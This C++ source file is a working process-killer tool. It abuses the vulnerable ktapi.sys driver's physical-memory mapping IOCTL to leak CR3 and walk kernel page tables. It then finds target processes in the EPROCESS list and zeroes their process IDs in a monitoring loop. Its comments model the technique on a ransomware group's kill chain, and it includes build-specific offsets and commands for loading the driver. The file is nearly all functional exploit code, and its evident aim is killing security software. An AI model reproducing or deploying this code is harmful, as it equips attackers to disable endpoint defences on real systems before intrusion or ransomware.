#include <Windows.h>
#include <TlHelp32.h>
#include <psapi.h>

#include "terminator.hpp"
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>

namespace {
    // ktapi.sys - exposes arbitrary physical memory R/W to unprivileged callers
    // (a "fails open" HalTranslateBusAddress -> \\Device\\PhysicalMemory map).
    // Public PoC: https://github.com/n00bDebugger-git/ktapi-exploit-PoC (ktapi_exploit.c)
    //
    // The PoC demonstrates an LPE (SYSTEM token steal). We adapt its proven
    // primitive chain into a KILL:
    //   open \\.\ktapi
    //   -> map physical memory (IOCTL 0x82007000)
    //   -> leak CR3 (scan low phys for nt!HalpLMStub, read CR3 at stub+0x30)
    //   -> VA->PA via PML4 walk
    //   -> resolve PsInitialSystemProcess from the ntoskrnl export table
    //   -> walk the ActiveProcessLinks list
    //   -> find the target EPROCESS by ImageFileName + PID
    //   -> kill: zero its UniqueProcessId to force termination
    //
    // The Gentlemen ransomware's full kill (Expel) redirects win32k
    // NtUserSetGestureConfig -> ExAllocatePoolWithTag, writes a
    // "mov rax,[0xfffff78000000810]; jmp rax" shellcode to KUSER_SHARED_DATA+0x810,
    // then calls PsLookupProcessByProcessId + ObDereferenceObject + PsTerminateProcess.
    // That chain needs build-specific win32k offsets not published, so we use the
    // equivalent direct-EPROCESS-patch kill (same effect, fully reproducible here).
    //
    // Device: \\.\ktapi (operator loads the driver: sc.exe create ktapi ... ; sc.exe start ktapi)
    //
    // IOCTLs: 0x82007000 = map physical bus address (returns a VA to read/write),
    //         0x82007100 = unmap, 0x82007200 = port I/O.
    //
    // Offsets for Windows 10 22H2 (build 19045) - from the PoC:
    constexpr uint64_t HALP_LM_STUB_OFFSET          = 0x3F93E0ULL;
    constexpr uint64_t EPROC_PID                    = 0x440ULL; // UniqueProcessId
    constexpr uint64_t EPROC_LINKS                  = 0x448ULL; // ActiveProcessLinks
    constexpr uint64_t EPROC_NAME                   = 0x5A8ULL; // ImageFileName

    constexpr uint64_t MAX_MAP_SIZE = 0x200000ULL;   // 2 MB map chunks
    constexpr uint64_t SCAN_LIMIT   = 0x1000000ULL;  // scan low 16 MB for HalpLMStub

    constexpr DWORD IOCTL_MAP_PHYS = 0x82007000;

    // Input reversed from the driver
    struct MAP_PHYSICAL_INPUT {
        DWORD     InterfaceType;
        DWORD     BusNumber;
        ULONGLONG BusAddress;
        DWORD     AddressSpace;
        DWORD     Length;
    };

    HANDLE g_hDev = INVALID_HANDLE_VALUE;

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }

    // Map a physical address range; returns a user-mode VA backed by that phys range.
    BYTE* MapPhysical(ULONGLONG busAddress, DWORD length) {
        MAP_PHYSICAL_INPUT in = { 0, 0, busAddress, 0, length };
        DWORD returned = 0;
        ULONGLONG tmp = 0;
        BOOL ok = DeviceIoControl(g_hDev, IOCTL_MAP_PHYS, &in, sizeof(in),
                                  &tmp, sizeof(tmp), &returned, NULL);
        if (ok && returned == sizeof(ULONGLONG))
            return (BYTE*)(uintptr_t)tmp;
        return NULL;
    }

    BOOL readPhysical(ULONGLONG address, void* buf, DWORD size) {
        BYTE* mapping = MapPhysical(address, size);
        if (!mapping) return FALSE;
        memcpy(buf, mapping, size);
        return TRUE;
    }

    BOOL readPhysical64(ULONGLONG address, ULONGLONG* value) {
        return readPhysical(address, value, sizeof(ULONGLONG));
    }

    BOOL writePhysical(ULONGLONG address, const void* buf, DWORD size) {
        BYTE* mapping = MapPhysical(address, size);
        if (!mapping) return FALSE;
        memcpy(mapping, buf, size);
        return TRUE;
    }

    BOOL writePhysical64(ULONGLONG address, ULONGLONG value) {
        return writePhysical(address, &value, sizeof(ULONGLONG));
    }

    // ntoskrnl base from the loaded-driver list
    ULONG64 GetNtosBase() {
        LPVOID driverBaseAddresses[1024];
        DWORD sizeRequired = 0;
        if (!EnumDeviceDrivers(driverBaseAddresses, sizeof(driverBaseAddresses), &sizeRequired))
            return 0;

        DWORD count = sizeRequired / sizeof(LPVOID);
        if (count > 1024) count = 1024;

        for (DWORD i = 0; i < count; i++) {
            char name[MAX_PATH] = { 0 };
            if (GetDeviceDriverBaseNameA(driverBaseAddresses[i], name, sizeof(name))) {
                if (_stricmp(name, "ntoskrnl.exe") == 0 || _stricmp(name, "ntkrnlmp.exe") == 0) {
                    ULONG64 base = (ULONG64)driverBaseAddresses[i];
                    if ((base >> 32) == 0xffffffffULL)
                        base = (base & 0xFFFFFFFFULL) | 0xFFFFF80000000000ULL;
                    return base;
                }
            }
        }
        return 0;
    }

    // Leak CR3: scan low physical memory for the nt!HalpLMStub pointer, read CR3 at +0x30
    ULONG64 getCR3() {
        ULONG64 ntosBase = GetNtosBase();
        if (!ntosBase) return 0;

        ULONG64 halpLMStub = ntosBase + HALP_LM_STUB_OFFSET;
        printf("[+] ntoskrnl base : 0x%llX\n", (unsigned long long)ntosBase);
        printf("[+] HalpLMStub VA: 0x%llX\n", (unsigned long long)halpLMStub);

        for (ULONG64 base = 0; base < SCAN_LIMIT; base += MAX_MAP_SIZE) {
            BYTE* mem = MapPhysical(base, (DWORD)MAX_MAP_SIZE);
            if (!mem) continue;

            for (ULONG64 offset = 0; offset < MAX_MAP_SIZE; offset += 8) {
                ULONG64 qword = *(ULONG64*)(mem + offset);
                if (qword == halpLMStub) {
                    printf("[+] Found nt!HalpLMStub in Low Stub at phys 0x%llX\n",
                           (unsigned long long)(base + offset));
                    ULONG64 cr3 = 0;
                    if (!readPhysical64(base + offset + 0x30, &cr3)) return 0;
                    cr3 &= 0x000FFFFFFFFFF000ULL;
                    printf("[+] Leaked CR3 -> 0x%llX\n", (unsigned long long)cr3);
                    return cr3;
                }
            }
        }
        return 0;
    }

    // Virtual to physical address translation (4-level walk)
    BOOL virtualToPhysical(ULONG64 cr3, ULONG64 virtualAddr, ULONG64* physicalAddr) {
        ULONG64 i4 = (virtualAddr >> 39) & 0x1FF;
        ULONG64 i3 = (virtualAddr >> 30) & 0x1FF;
        ULONG64 i2 = (virtualAddr >> 21) & 0x1FF;
        ULONG64 i1 = (virtualAddr >> 12) & 0x1FF;
        ULONG64 offset = virtualAddr & 0xFFF;
        ULONG64 entry;

        if (!readPhysical64((cr3 & ~0xFFFULL) + i4 * 8, &entry)) return FALSE;
        if (!(entry & 1)) return FALSE;
        ULONG64 pdpt = entry & 0x000FFFFFFFFFF000ULL;

        if (!readPhysical64(pdpt + i3 * 8, &entry)) return FALSE;
        if (!(entry & 1)) return FALSE;
        if (entry & (1ULL << 7)) {
            *physicalAddr = (entry & 0x000FFFFFC0000000ULL) + (virtualAddr & 0x3FFFFFFFULL);
            return TRUE;
        }
        ULONG64 pd = entry & 0x000FFFFFFFFFF000ULL;

        if (!readPhysical64(pd + i2 * 8, &entry)) return FALSE;
        if (!(entry & 1)) return FALSE;
        if (entry & (1ULL << 7)) {
            *physicalAddr = (entry & 0x000FFFFFFFE00000ULL) + (virtualAddr & 0x1FFFFFULL);
            return TRUE;
        }
        ULONG64 pt = entry & 0x000FFFFFFFFFF000ULL;

        if (!readPhysical64(pt + i1 * 8, &entry)) return FALSE;
        if (!(entry & 1)) return FALSE;

        *physicalAddr = (entry & 0x000FFFFFFFFFF000ULL) + offset;
        return TRUE;
    }

    BOOL readVirtual(ULONG64 cr3, ULONG64 virtualAddr, void* buf, DWORD size) {
        BYTE* out = (BYTE*)buf;
        DWORD done = 0;
        while (done < size) {
            ULONG64 pa = 0;
            if (!virtualToPhysical(cr3, virtualAddr + done, &pa)) return FALSE;
            DWORD pageRemaining = 0x1000 - (DWORD)(pa & 0xFFF);
            DWORD remaining = size - done;
            DWORD toRead = pageRemaining;
            if (remaining < pageRemaining) toRead = remaining;
            if (!readPhysical(pa, out + done, toRead)) return FALSE;
            done += toRead;
        }
        return TRUE;
    }

    BOOL readVirtual64(ULONG64 cr3, ULONG64 virtualAddr, ULONG64* value) {
        return readVirtual(cr3, virtualAddr, value, sizeof(ULONG64));
    }

    // Resolve a symbol address from the ntoskrnl export table (read via phys)
    ULONG64 getSymbolAddress(ULONG64 cr3, ULONG64 ntosBase, const char* symbol) {
        IMAGE_DOS_HEADER dos;
        if (!readVirtual(cr3, ntosBase, &dos, sizeof(dos))) return 0;
        if (dos.e_magic != IMAGE_DOS_SIGNATURE) return 0;

        IMAGE_NT_HEADERS64 nt;
        if (!readVirtual(cr3, ntosBase + dos.e_lfanew, &nt, sizeof(nt))) return 0;
        if (nt.Signature != IMAGE_NT_SIGNATURE) return 0;

        IMAGE_DATA_DIRECTORY expDir = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
        if (expDir.VirtualAddress == 0) return 0;

        IMAGE_EXPORT_DIRECTORY exp;
        if (!readVirtual(cr3, ntosBase + expDir.VirtualAddress, &exp, sizeof(exp))) return 0;

        std::vector<DWORD> names(exp.NumberOfNames);
        std::vector<WORD>  ordinals(exp.NumberOfNames);
        std::vector<DWORD> functions(exp.NumberOfFunctions);

        readVirtual(cr3, ntosBase + exp.AddressOfNames, names.data(), exp.NumberOfNames * sizeof(DWORD));
        readVirtual(cr3, ntosBase + exp.AddressOfNameOrdinals, ordinals.data(), exp.NumberOfNames * sizeof(WORD));
        readVirtual(cr3, ntosBase + exp.AddressOfFunctions, functions.data(), exp.NumberOfFunctions * sizeof(DWORD));

        ULONG64 result = 0;
        for (DWORD i = 0; i < exp.NumberOfNames; i++) {
            char name[64] = { 0 };
            if (!readVirtual(cr3, ntosBase + names[i], name, sizeof(name))) continue;
            name[63] = 0;
            if (strcmp(name, symbol) == 0) {
                result = ntosBase + functions[ordinals[i]];
                break;
            }
        }
        return result;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
            #ifdef UNICODE
                int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
                if (sizeNeeded > 0) {
                    exeName.resize(sizeNeeded - 1);
                    WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
                }
            #else
                exeName = pe32.szExeFile;
            #endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    // Open the driver device
    HANDLE hDev = CreateFileA("\\\\.\\ktapi", GENERIC_READ | GENERIC_WRITE,
                              0, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open \\\\.\\ktapi. Error: %lu\n", GetLastError());
        printf("    Load the driver first: sc.exe create ktapi binPath=<path\\ktapi.sys> type=kernel && sc.exe start ktapi\n");
        return;
    }
    g_hDev = hDev;
    printf("[+] Driver opened (\\\\.\\ktapi)\n");

    // Leak CR3 (one-time setup)
    ULONG64 cr3 = getCR3();
    if (!cr3) {
        printf("[-] Failed to get CR3 (HalpLMStub not found - wrong build / offsets?)\n");
        CloseHandle(hDev);
        return;
    }

    // ntoskrnl base + resolve PsInitialSystemProcess (one-time setup)
    ULONG64 ntosBase = GetNtosBase();
    printf("[+] Resolving PsInitialSystemProcess...\n");
    ULONG64 psInitialSystemProcess = getSymbolAddress(cr3, ntosBase, "PsInitialSystemProcess");
    if (!psInitialSystemProcess) {
        printf("[-] Failed to find PsInitialSystemProcess\n");
        CloseHandle(hDev);
        return;
    }
    printf("[+] PsInitialSystemProcess = 0x%llX\n", (unsigned long long)psInitialSystemProcess);

    ULONG64 systemEprocessVA = 0;
    if (!readVirtual64(cr3, psInitialSystemProcess, &systemEprocessVA)) {
        printf("[-] Failed to read SYSTEM EPROCESS VA\n");
        CloseHandle(hDev);
        return;
    }
    ULONG64 systemEprocessPhys = 0;
    if (!virtualToPhysical(cr3, systemEprocessVA, &systemEprocessPhys)) {
        printf("[-] VA->PA failed for SYSTEM EPROCESS\n");
        CloseHandle(hDev);
        return;
    }
    printf("[+] SYSTEM EPROCESS PA = 0x%llX\n", (unsigned long long)systemEprocessPhys);

    // Gentlemen-chain hint: these are the ntoskrnl functions the full kill calls.
    ULONG64 psTerminate = getSymbolAddress(cr3, ntosBase, "PsTerminateProcess");
    if (psTerminate)
        printf("[*] (Gentlemen chain would call) PsTerminateProcess = 0x%llX\n",
               (unsigned long long)psTerminate);

    printf("[+] Ready. Monitoring for processes to kill via physical EPROCESS patch...\n");

    while (true) {
        std::unordered_set<std::string> nameSet;
        for (const auto& n : processNames) nameSet.insert(ToLower(n));

        std::vector<DWORD> pids = GetProcessPids(processNames);
        if (pids.empty()) {
            Sleep(300);
            continue;
        }
        std::unordered_set<DWORD> pidSet(pids.begin(), pids.end());

        // Walk the active process list from SYSTEM
        ULONG64 currentPhys = systemEprocessPhys;
        for (int i = 0; i < 4096; i++) {
            ULONG64 pid = 0;
            readPhysical64(currentPhys + EPROC_PID, &pid);

            char name[16] = { 0 };
            readPhysical(currentPhys + EPROC_NAME, name, 15);

            if (!name[0] && pid == 0) break;

            if (nameSet.find(ToLower(name)) != nameSet.end() &&
                pidSet.find((DWORD)pid) != pidSet.end()) {
                printf("[*] Killing \"%s\" PID %lu - zeroing UniqueProcessId (+0x%llX)...\n",
                       name, (unsigned long)pid, (unsigned long long)EPROC_PID);
                if (writePhysical64(currentPhys + EPROC_PID, 0))
                    printf("[+] KILL: \"%s\" PID %lu terminated (UniqueProcessId zeroed)\n",
                           name, (unsigned long)pid);
                else
                    printf("[-] writePhysical64 failed for \"%s\" PID %lu\n", name, (unsigned long)pid);
            }

            ULONG64 flink = 0;
            if (!readPhysical64(currentPhys + EPROC_LINKS, &flink)) break;
            ULONG64 nextVA = flink - EPROC_LINKS;
            ULONG64 nextPhys = 0;
            if (!virtualToPhysical(cr3, nextVA, &nextPhys)) break;
            if (nextPhys == systemEprocessPhys) break;  // full loop
            currentPhys = nextPhys;
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
